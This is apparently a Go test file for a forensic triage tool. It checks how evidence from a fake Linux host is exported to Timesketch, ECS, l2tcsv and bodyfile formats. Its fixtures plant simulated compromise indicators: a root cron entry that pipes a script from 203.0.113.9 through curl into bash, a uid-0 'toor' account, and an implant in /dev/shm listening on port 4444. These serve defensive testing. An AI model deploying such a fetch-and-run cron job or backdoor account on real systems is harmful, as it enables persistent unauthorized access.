package analysis

import (
	"bufio"
	"encoding/csv"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestExportarFormatos(t *testing.T) {
	dir := coletaFalsaHost(t, "linux", "srv-web04", "exp", map[string]string{
		"arquivos/etc/passwd":          "root:x:0:0:root:/root:/bin/bash\ntoor:x:0:0::/root:/bin/bash\n",
		"arquivos/etc/cron.d/x":        "* * * * * root curl http://203.0.113.9/a.sh | bash\n",
		"processos/processos_proc.csv": procHdr + "900,1,implante,0,2027-01-02T10:00:00Z,/dev/shm/x (deleted),true,bb11,/dev/shm/x --porta 4444,/\n",
		"arquivos/bodyfile.txt":        "0|/etc/passwd|131|r/rrw-r--r--|0|0|1800|1798800000|1798800001|1798800002|1798700000\nlinha quebrada\n",
	})
	r, err := Analisar(dir, Opcoes{SemSigma: true}, "teste")
	if err != nil {
		t.Fatal(err)
	}
	// eventos com todos os campos que a exportação conhece
	h := time.Date(2027, 1, 2, 11, 0, 0, 0, time.UTC)
	r.Eventos = append(r.Eventos,
		Evento{Horario: h, Fonte: "wtmp", Tipo: "login", Descricao: "ana em pts/0", Arquivo: "arquivos/var/log/wtmp",
			Campos: campos("usuario", "ana", "terminal", "pts/0", "ip", "198.51.100.7", "pid", "0")},
		Evento{Horario: h, Fonte: "btmp", Tipo: "login com falha", Descricao: "root", Arquivo: "arquivos/var/log/btmp", Campos: campos("usuario", "root", "ip", "não é ip")},
		Evento{Horario: h, Fonte: "navegador", Tipo: "download", Descricao: "http://x/a.exe -> /home/ana/a.exe", Arquivo: "navegadores/x",
			Campos: campos("url", "http://x/a.exe", "usuario", "ana", "navegador", "Firefox", "destino", "/home/ana/a.exe", "sha256", "AB12")},
		Evento{Horario: h, Fonte: "Sigma", Tipo: "detecção alta", Descricao: "Regra \"X\" <a&b>", Arquivo: "logs/x.evtx", Destaque: true, Nivel: "alta",
			Campos: campos("regra", "Regra X", "regra_id", "1234", "maquina", "WS01")},
		Evento{Horario: h, Fonte: "auditd", Tipo: "comando suspeito", Descricao: "curl|bash", Arquivo: "a", Destaque: true, Nivel: "alta",
			Campos: campos("comando", "curl x | bash", "caminho", "/usr/bin/curl", "pid", "77", "ppid", "1", "uid", "0", "tecnica", "T1059.004")})
	c, err := Abrir(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Fechar()
	out := t.TempDir()
	arqs, err := r.Exportar(c, []string{"timesketch", "ecs", "ecs-bulk", "l2tcsv", "bodyfile"}, out)
	if err != nil || len(arqs) != 5 {
		t.Fatalf("exportar: %v %v", err, arqs)
	}
	if _, err := r.Exportar(c, []string{"xml"}, out); err == nil {
		t.Error("formato desconhecido aceito")
	}
	linhas := func(nome string) []map[string]any {
		f, err := os.Open(filepath.Join(out, nome))
		if err != nil {
			t.Fatal(err)
		}
		defer f.Close()
		var ds []map[string]any
		sc := bufio.NewScanner(f)
		sc.Buffer(nil, 1<<20)
		for sc.Scan() {
			var d map[string]any
			if err := json.Unmarshal(sc.Bytes(), &d); err != nil {
				t.Fatalf("%s: linha não é JSON: %v", nome, err)
			}
			ds = append(ds, d)
		}
		return ds
	}
	ts := linhas("timesketch.jsonl")
	if len(ts) != len(r.Eventos) {
		t.Fatalf("timesketch: %d linhas para %d eventos", len(ts), len(r.Eventos))
	}
	for _, d := range ts {
		dt, _ := d["datetime"].(string)
		if _, err := time.Parse("2006-01-02T15:04:05.000000-07:00", dt); err != nil || d["message"] == "" || d["timestamp_desc"] == "" || d["hostname"] != "srv-web04" {
			t.Fatalf("linha do Timesketch inválida: %v", d)
		}
	}
	ecs := linhas("ecs.ndjson")
	if bulk := linhas("ecs_bulk.ndjson"); len(bulk) != 2*len(ecs) || bulk[0]["index"] == nil || bulk[1]["@timestamp"] == nil {
		t.Errorf("ecs-bulk: %d linhas para %d documentos", len(bulk), len(ecs))
	}
	achar := func(mensagem string) map[string]any {
		for _, d := range ecs {
			if strings.HasPrefix(d["message"].(string), mensagem) {
				return d
			}
		}
		t.Fatalf("documento %q não exportado", mensagem)
		return nil
	}
	campo := func(d map[string]any, caminho string) any {
		var v any = d
		for _, p := range strings.Split(caminho, ".") {
			m, ok := v.(map[string]any)
			if !ok {
				return nil
			}
			v = m[p]
		}
		return v
	}
	for _, q := range []struct {
		msg, caminho string
		quer         any
	}{
		{"ana em pts/0", "source.ip", "198.51.100.7"},
		{"ana em pts/0", "event.outcome", "success"},
		{"ana em pts/0", "user.name", "ana"},
		{"ana em pts/0", "process", nil}, // pid 0 não vira process.pid
		{"root", "event.outcome", "failure"},
		{"root", "source", nil}, // endereço que não é IP fica de fora (source.ip é do tipo ip)
		{"http://x/a.exe", "url.original", "http://x/a.exe"},
		{"http://x/a.exe", "file.hash.sha256", "ab12"},
		{"http://x/a.exe", "user_agent.name", "Firefox"},
		{"Regra \"X\"", "event.kind", "alert"},
		{"Regra \"X\"", "rule.id", "1234"},
		{"Regra \"X\"", "event.severity", float64(4)},
		{"curl|bash", "process.pid", float64(77)},
		{"curl|bash", "process.parent.pid", float64(1)},
		{"curl|bash", "process.executable", "/usr/bin/curl"},
		{"curl|bash", "threat.framework", "MITRE ATT&CK"},
		{"implante (PID 900)", "process.command_line", "/dev/shm/x --porta 4444"},
		{"implante (PID 900)", "host.name", "srv-web04"},
		{"implante (PID 900)", "ecs.version", versaoECS},
	} {
		if got := campo(achar(q.msg), q.caminho); got != q.quer {
			t.Errorf("%s: %s = %v, queria %v", q.msg, q.caminho, got, q.quer)
		}
	}
	f, _ := os.Open(filepath.Join(out, "linha_do_tempo_l2t.csv"))
	regs, err := csv.NewReader(f).ReadAll()
	f.Close()
	if err != nil || len(regs) != len(r.Eventos)+1 || len(regs[0]) != 17 || regs[0][0] != "date" {
		t.Fatalf("l2tcsv: %v, %d linhas", err, len(regs))
	}
	for _, l := range regs[1:] {
		if _, err := time.Parse("01/02/2006 15:04:05", l[0]+" "+l[1]); err != nil || l[2] != "UTC" || len(l[3]) != 4 {
			t.Fatalf("linha l2t inválida: %v", l)
		}
	}
	body, _ := os.ReadFile(filepath.Join(out, "bodyfile.txt"))
	if string(body) != "0|/etc/passwd|131|r/rrw-r--r--|0|0|1800|1798800000|1798800001|1798800002|1798700000\n" {
		t.Errorf("bodyfile: %q", body)
	}

	// coleta sem bodyfile nem $MFT: avisa e não deixa arquivo vazio
	vazia := coletaFalsa(t, "vazia", map[string]string{"arquivos/etc/passwd": "root:x:0:0:root:/root:/bin/bash\n"})
	r2, _ := Analisar(vazia, Opcoes{SemSigma: true}, "teste")
	c2, _ := Abrir(vazia)
	defer c2.Fechar()
	out2 := t.TempDir()
	arqs, err = r2.Exportar(c2, []string{"bodyfile"}, out2)
	if err != nil || len(arqs) != 0 || !strings.Contains(strings.Join(r2.Avisos, " "), "bodyfile não exportado") {
		t.Errorf("sem bodyfile: %v %v %v", err, arqs, r2.Avisos)
	}
	if _, err := os.Stat(filepath.Join(out2, "bodyfile.txt")); err == nil {
		t.Error("bodyfile vazio deixado na pasta")
	}
}
